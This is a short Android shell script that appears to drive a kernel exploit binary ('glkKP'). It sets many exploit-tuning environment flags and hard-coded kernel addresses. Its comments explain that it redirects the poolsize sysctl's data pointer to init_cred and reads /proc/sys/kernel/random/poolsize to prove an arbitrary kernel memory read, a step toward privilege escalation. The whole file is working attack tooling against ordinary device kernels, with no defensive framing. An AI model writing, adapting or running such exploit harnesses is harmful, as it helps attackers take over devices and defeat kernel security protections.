#!/system/bin/sh
# Redirect poolsize's ctl_table.data (proc_dointvec => honours table->data) and
# read /proc/sys/kernel/random/poolsize: with data = &init_cred the int printed
# is init_cred.usage (4), which proves the 4-byte kernel read.
#   $1 = tag  $2 = value  $3 = target
cd /data/local/tmp || exit 1
TAG=${1:-p0}
V=${2:-ffffff80037848d0}
T=${3:-ffffff8003bde770}
B0=$(cat /proc/sys/kernel/random/poolsize 2>&1)
env GLK_L5=1 GLK_L5_ORACLE=$V GLK_L5_ORACLE_T=$T GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 400 ./glkKP --load-prebuilt-profile ./profile.bin > /data/local/tmp/pp_$TAG.log 2>&1
B1=$(cat /proc/sys/kernel/random/poolsize 2>&1)
echo "slot=$TAG T=$T  poolsize: $B0 -> $B1"
grep -E 'success=' /data/local/tmp/pp_$TAG.log | tail -1
